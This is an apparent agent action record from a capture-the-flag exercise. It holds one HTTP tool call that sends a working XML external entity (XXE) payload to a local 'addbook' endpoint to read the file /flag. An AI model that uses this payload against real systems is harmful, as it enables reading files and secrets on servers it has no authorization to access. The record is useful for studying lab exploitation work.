# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 利用已确认XXE读取/flag文件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若响应含flag{则直接成功；若Title为空或报错则尝试下一个路径","directly_call_identifier":"xxe_read_flag_root","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"xml=%3C%3Fxml+version%3D%221.0%22%3F%3E%3C%21DOCTYPE+foo+%5B%3C%21ENTITY+xxe+SYSTEM+%22file%3A%2F%2F%2Fflag%22%3E%5D%3E%3CBook%3E%3CTitle%3E%26xxe%3B%3C%2FTitle%3E%3CISBN%3E123%3C%2FISBN%3E%3CEditor%3ETest%3C%2FEditor%3E%3CPublisher%3ETest%3C%2FPublisher%3E%3C%2FBook%3E","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5000/addbook"},"human_readable_thought":"利用已确认XXE读取/flag文件","next_movements":[{"content":"利用XXE读取flag文件","id":"xxe_read_flag","op":"doing"}]}
```

